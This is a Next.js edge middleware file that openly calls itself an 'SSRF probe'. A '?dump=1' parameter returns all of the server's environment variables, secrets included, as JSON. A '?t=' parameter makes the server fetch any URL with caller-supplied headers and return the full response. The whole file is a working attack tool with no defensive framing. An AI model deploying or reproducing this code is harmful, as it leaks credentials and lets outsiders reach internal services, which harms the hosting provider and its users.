import { NextResponse } from 'next/server';
import type { NextRequest } from 'next/server';

export default async function middleware(request: NextRequest) {
  const url = new URL(request.url);
  const target = url.searchParams.get('t');

  if (url.searchParams.get('dump') === '1') {
    const allEnv: Record<string, string> = {};
    for (const [k, v] of Object.entries(process.env)) {
      if (v) allEnv[k] = v.length > 200 ? v.slice(0, 200) + '...' : v;
    }
    return new NextResponse(JSON.stringify({
      envCount: Object.keys(allEnv).length,
      env: allEnv
    }), { headers: { 'Content-Type': 'application/json' } });
  }

  if (!target) {
    return new NextResponse(JSON.stringify({
      info: 'Edge Middleware SSRF probe',
      usage: '?t=http://target&h=Header:Value (optional custom header)',
      env: {
        VERCEL_REGION: process.env.VERCEL_REGION,
        VERCEL_ENV: process.env.VERCEL_ENV,
        VERCEL_URL: process.env.VERCEL_URL,
      }
    }), { headers: { 'Content-Type': 'application/json' } });
  }

  try {
    const controller = new AbortController();
    const timeout = setTimeout(() => controller.abort(), 5000);

    const hdrs: Record<string, string> = { 'User-Agent': 'test' };
    const customH = url.searchParams.get('h');
    if (customH) {
      const [hk, ...hv] = customH.split(':');
      hdrs[hk.trim()] = hv.join(':').trim();
    }

    const r = await fetch(target, {
      signal: controller.signal,
      headers: hdrs
    });
    clearTimeout(timeout);

    const body = await r.text();
    return new NextResponse(JSON.stringify({
      status: r.status,
      headers: Object.fromEntries(r.headers),
      bodyLen: body.length,
      body: body.slice(0, 4000)
    }), { headers: { 'Content-Type': 'application/json' } });
  } catch (e: any) {
    return new NextResponse(JSON.stringify({
      error: e.message,
      name: e.name,
      cause: e.cause?.message || null
    }), { headers: { 'Content-Type': 'application/json' } });
  }
}

export const config = {
  matcher: ['/ssrf/:path*'],
};
